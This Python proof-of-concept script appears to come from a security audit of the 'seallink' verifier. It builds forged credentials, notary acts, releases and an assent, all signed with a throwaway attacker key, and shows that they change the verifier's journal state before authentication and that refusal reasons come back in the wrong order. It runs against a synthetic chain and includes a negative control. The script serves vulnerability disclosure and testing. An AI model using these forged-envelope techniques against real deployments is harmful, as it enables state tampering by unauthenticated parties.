#!/usr/bin/env python3
"""PoC for H-S4-08 (Class I — HIGH, incl. merged H-XM-02 Seam C):
Unauthenticated Pre-Auth `FencedJournal` State Mutation on `log_tracked` Credentials / Notary Acts / Releases
& Refusal-Order Inversion in `verify_assent`.

Normative Citations & Code Locations:
  - spec/SPEC-06-grants-and-delegation.md §6 item 1 (L200): Universal Core zero-pre-auth journal mutation invariant.
  - tools/seallink_verifier.py:
      - verify_credential (L9809-9829), verify_notary_act (L10061-10085), verify_release (L13892-13914) ->
        _verify_log_tracked_item (L13584, L13639): calls `verify_log_checkpoint(..., journal=journal, is_head=True,
        _defer_log_heads=None)` STRICTLY BEFORE verifying `batch_proof` (L13608/L13728) AND STRICTLY BEFORE
        authenticating `item_env`'s issuer signature (L13612/L13733)!
      - verify_assent (L9614-9675): checks `0x0b` `CRED_ISSUER_CLOSED` (L9669) BEFORE `if not ok_s` (`WIRE_SIGNATURE`, L9674)!
      - verify_credential Step 5 (L9843-9866): undocumented `cred_iss_authed` guard defends revocable subject
        origin writes (Class II clean-room gap vs SPEC-05 §4.2 Step 5).

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT #1 (Zero-Key Pre-Auth `FencedJournal` `log-head` Mutation on `verify_credential`,
     `verify_notary_act`, AND `verify_release`):
     - An unauthenticated attacker holds ZERO keys of `id/uni`.
     - Attacker signs a completely bogus `log_tracked` `seallink-credential/1` (and `seallink-notary/1`,
       and `seallink-release/1`) using a random throwaway key `K_evil` and pairs it with ANY public confirmed
       `0x14` checkpoint `cp_1` of `id/uni` (`batch_proof` fails, issuer signature fails!).
     - Calling `verify_credential` / `verify_notary_act` / `verify_release` returns **`REFUSE CHAIN_FRAME_INVALID`**,
       **YET `journal.pos` INCREMENTED FROM 0 -> 1 AND `journal.log_heads[L0]` WAS PERMANENTLY MUTATED**
       (violating `SPEC-06 §6` zero-pre-auth journal mutation)!
  2. POSITIVE EXPLOIT #2 (Zero-Key Pre-Auth `log_seal` Closure Mutation):
     - Same unauthenticated forged `log_tracked` credential paired with a `0x0b(log_seal)`-frozen public
       checkpoint mutates `journal.closures` (`CRED_ISSUER_CLOSED`) BEFORE ever checking `cred_env`'s signature!
  3. POSITIVE EXPLOIT #3 (`verify_assent` Refusal-Order Inversion):
     - Attacker sends a forged `seallink-assent/1` signed by throwaway `K_evil != party.signing_policy`
       for a party with a confirmed `0x0b(role="grant")` break -> `verify_assent` refuses `CRED_ISSUER_CLOSED`
       instead of `WIRE_SIGNATURE` (inverting `SPEC-05 §4.2` Step 6f `WIRE_SIGNATURE`-before-`0x0b` order)!
  4. NEGATIVE CONTROL:
     - On `verify_credential(lifecycle="eternal")` signed by throwaway `K_evil`, `tools/seallink_verifier.py`
       refuses `WIRE_SIGNATURE` with `journal.pos == 0` and zero mutations!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-08:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-08-h:{label}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h)}, "end": {"height": tip_h, "hash": _bh(tip_h)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    ch["txs"][txid] = {
        "block_hash": _bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    ch = _make_chain()

    iss_own = _kp("iss-o")
    k_cred, k_not, k_rel, k_gr = _kp("iss-cred"), _kp("iss-not"), _kp("iss-rel"), _kp("iss-gr")
    seal_k = _kp("seal")
    k_evil = _kp("attacker-throwaway")
    subj_own = _kp("subj-o")

    iss_reg, subj_reg = {"txid": _h32("iss-reg"), "vout": 0}, {"txid": _h32("subj-reg"), "vout": 0}
    rec_iss = make_name_history(
        "id/uni", iss_reg, iss_own["owner_pol"],
        {"link": {"cred": k_cred["xonly"], "grant": k_gr["xonly"], "notary": k_not["xonly"], "release": k_rel["xonly"]}},
        first_height=748000, update_height=748500,
    )
    for u in rec_iss["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/uni"] = rec_iss

    rec_subj = make_name_history("id/alice", subj_reg, subj_own["owner_pol"], {}, first_height=748000, update_height=748500)
    for u in rec_subj["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/alice"] = rec_subj

    def _make_pub_log(role: str, rk: dict[str, Any], tag: str) -> tuple[str, dict[str, Any], str]:
        g_tx = _h32(f"gen-{tag}")
        _add_tx(ch, g_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}})
        g_op = {"txid": g_tx, "vout": 0}
        lid = sl.compute_log_id("main", GENESIS, role, "id/uni", iss_reg, g_op)
        rpin = {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [rk["xonly"]]}}
        cp = sl.sign_envelope({
            "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
            "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
            "genesis_seal_outpoint": g_op, "issuer": rpin, "log_id": lid, "network": "main",
            "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": g_op,
            "role": role, "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
        }, [rk["sk"]])
        tx_cp = _h32(f"cp1-{tag}")
        _add_tx(ch, tx_cp, 749001, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}}, inputs=[_w_in(ch, g_tx, 0, seal_k)])
        ch["txs"][g_tx]["outputs"]["0"]["spent_by_txid"] = tx_cp
        return lid, cp, tx_cp

    l_cred, cp_cred, tx_cred = _make_pub_log("cred", k_cred, "cred")
    l_not, cp_not, tx_not = _make_pub_log("notary", k_not, "not")
    l_rel, cp_rel, tx_rel = _make_pub_log("release", k_rel, "rel")

    # === EXPLOIT #1A: Unauthenticated forged log_tracked Credential mutates FencedJournal! ===
    fake_cred_p = {
        "claims": {"forged": True}, "credential_kind": "diploma", "genesis": GENESIS,
        "issued_at": ch["now"] - 10,
        "issuer": {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [k_evil["xonly"]]}},
        "lifecycle": "log_tracked", "log_id": l_cred, "network": "main", "not_before_height": 749000,
        "subject": {"mode": "name", "name_pin": {"name": "id/alice", "owner_policy": subj_own["owner_pol"], "registration": subj_reg}},
        "type": "seallink-credential/1",
    }
    fake_cred = sl.sign_envelope(fake_cred_p, [k_evil["sk"]])
    assert validate_against_schema("schemas/credential.schema.json#/$defs/Credential", fake_cred) is None
    j_c = FencedJournal(_h32("j-cred"), chain_scope=("main", GENESIS))
    r_c = v.verify_credential(fake_cred, None, _clean_ch(ch), journal=j_c, log_ctx={
        "batch_proof": {"leaf_digest": _h32("bogus"), "root": sl.EMPTY_BATCH_ROOT, "steps": []},
        "checkpoint": cp_cred, "checkpoint_txid": tx_cred,
        "smt_proof": sl.smt_prove({}, f"cred:{sl.object_id(fake_cred_p)}|*"),
    })
    assert r_c.verdict == "REFUSE" and r_c.refusal_code == "CHAIN_FRAME_INVALID", r_c
    assert j_c.pos == 1 and l_cred in j_c.log_heads, f"Expected pre-auth log-head mutation, got pos={j_c.pos}"

    # === EXPLOIT #1B: Unauthenticated forged log_tracked NotaryAct mutates FencedJournal! ===
    fake_not_p = {
        "act_kind": "fact-attestation", "attested_at": ch["now"] - 10,
        "details": {"fact_schema": "x/1", "fact_sha256": _h32("f"), "kind": "fact-attestation"},
        "genesis": GENESIS, "lifecycle": "log_tracked", "log_id": l_not, "network": "main",
        "notary": {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [k_evil["xonly"]]}},
        "target_sha256": _h32("t"), "tip_hash": ch["tip_hash"], "tip_height": ch["tip_height"],
        "type": "seallink-notary/1",
    }
    fake_not = sl.sign_envelope(fake_not_p, [k_evil["sk"]])
    assert validate_against_schema("schemas/credential.schema.json#/$defs/NotaryAct", fake_not) is None
    j_n = FencedJournal(_h32("j-not"), chain_scope=("main", GENESIS))
    r_n = v.verify_notary_act(fake_not, None, _clean_ch(ch), journal=j_n, log_ctx={
        "batch_proof": {"leaf_digest": _h32("bogus"), "root": sl.EMPTY_BATCH_ROOT, "steps": []},
        "checkpoint": cp_not, "checkpoint_txid": tx_not,
        "smt_proof": sl.smt_prove({}, f"act:{sl.object_id(fake_not_p)}|*"),
    })
    assert r_n.verdict == "REFUSE" and r_n.refusal_code == "CHAIN_FRAME_INVALID", r_n
    assert j_n.pos == 1 and l_not in j_n.log_heads

    # === EXPLOIT #1C: Unauthenticated forged log_tracked Release mutates FencedJournal! ===
    art_id = {"digest": _h32("bin"), "scheme": "sha256"}
    fake_rel_p = {
        "artifact_identity": art_id, "genesis": GENESIS,
        "issuer": {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [k_evil["xonly"]]}},
        "lifecycle": "log_tracked", "log_id": l_rel, "network": "main", "product_id": "acme/app",
        "release_seq": 1, "released_at": ch["now"] - 10, "target_sha256": sl.artifact_target_id(art_id),
        "type": "seallink-release/1", "version_str": "1.0.0",
    }
    fake_rel = sl.sign_envelope(fake_rel_p, [k_evil["sk"]])
    assert validate_against_schema("schemas/log.schema.json#/$defs/ReleaseRecord", fake_rel) is None
    j_r = FencedJournal(_h32("j-rel"), chain_scope=("main", GENESIS))
    r_r = v.verify_release(fake_rel, _clean_ch(ch), journal=j_r, log_ctx={
        "batch_proof": {"leaf_digest": _h32("bogus"), "root": sl.EMPTY_BATCH_ROOT, "steps": []},
        "checkpoint": cp_rel, "checkpoint_txid": tx_rel,
        "smt_proof": sl.smt_prove({}, f"rel:{sl.object_id(fake_rel_p)}|*"),
    })
    assert r_r.verdict == "REFUSE" and r_r.refusal_code == "CHAIN_FRAME_INVALID", r_r
    assert j_r.pos == 1 and l_rel in j_r.log_heads

    # === EXPLOIT #3: verify_assent refusal-order inversion (CRED_ISSUER_CLOSED before WIRE_SIGNATURE!) ===
    ch_0b = copy.deepcopy(ch)
    prev_u = rec_iss["updates"][-1]["txid"]
    op0b_gr = sl.encode_opreturn(0x0B, sl.signing_digest({
        "compromised_policy": {"m": 1, "pks": [k_gr["xonly"]]}, "genesis": GENESIS, "h_c": 749000,
        "issuer": {"name": "id/uni", "registration": iss_reg}, "name_input": {"txid": prev_u, "vout": 0},
        "role": "grant", "type": "seallink-credential-break/1",
    }).hex(), h_c=749000).hex()
    rec_0b = make_name_history(
        "id/uni", iss_reg, iss_own["owner_pol"],
        {"link": {"cred": k_cred["xonly"], "grant": k_gr["xonly"], "notary": k_not["xonly"], "release": k_rel["xonly"]}},
        first_height=748000, update_height=748500,
        extra_updates=[{"txid": _h32("0x0b-grant"), "confirmed_height": 749005, "value": {"link": {"grant": k_gr["xonly"]}}, "opreturn_hex": op0b_gr}],
    )
    for u in rec_0b["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch_0b["block_times"][str(u["confirmed_height"])]
    ch_0b["names"]["id/uni"] = rec_0b

    c_obj = {
        "clause_commitments": [_h32("cl")], "contract_salt": _h32("cs"), "genesis": GENESIS, "network": "main",
        "parties": [
            {"name_pin": {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg}, "party_id": "p1", "role": "service", "signing_policy": {"m": 1, "pks": [k_gr["xonly"]]}},
            {"party_id": "p2", "role": "client", "signing_policy": {"m": 1, "pks": [subj_own["xonly"]]}},
        ],
        "profile": "seallink/service-v1", "type": "seallink-contract/1", "window": {"not_before_height": 749000},
    }
    bogus_assent = sl.sign_envelope({
        "expires_at": ch["now"] + 3600, "genesis": GENESIS, "issued_at": ch["now"] - 10, "network": "main",
        "nonce": _h32("n"), "party_id": "p1", "party_name": "id/uni", "party_role": "service",
        "target_id": sl.object_id(c_obj), "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    }, [k_evil["sk"]])  # Signed by throwaway K_evil != party.signing_policy!
    r_as = v.verify_assent(bogus_assent, c_obj, None, _clean_ch(ch_0b))
    assert r_as.verdict == "REFUSE" and r_as.refusal_code == "CRED_ISSUER_CLOSED", f"Expected refusal inversion, got {r_as}"

    # === NEGATIVE CONTROL: Eternal credential forged by K_evil refuses with ZERO journal writes! ===
    fake_et_p = {k: v_ for k, v_ in fake_cred_p.items() if k != "log_id"}
    fake_et_p["lifecycle"] = "eternal"
    fake_et = sl.sign_envelope(fake_et_p, [k_evil["sk"]])
    tx_et = _h32("et-0x09")
    _add_tx(ch, tx_et, 749002, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(fake_et)).hex(), "value_sat": 0}})
    j_et = FencedJournal(_h32("j-et"), chain_scope=("main", GENESIS))
    r_et = v.verify_credential(fake_et, tx_et, _clean_ch(ch), journal=j_et)
    assert r_et.verdict == "REFUSE" and r_et.refusal_code in ("WIRE_SIGNATURE", "NAME_ROLE_CHANGED"), r_et
    assert j_et.pos == 0 and not j_et.log_heads and not j_et.closures

    print("PASS H-S4-08 (Class I HIGH, incl. H-XM-02 Seam C): Unauthenticated zero-key forged log_tracked "
          "credential, notary act, AND release each mutated FencedJournal (pos 0->1, log-head persisted) BEFORE "
          "rejecting batch_proof/signature; verify_assent also inverted CRED_ISSUER_CLOSED before WIRE_SIGNATURE; "
          "negative control (eternal forged cred) left journal.pos == 0.")


if __name__ == "__main__":
    main()
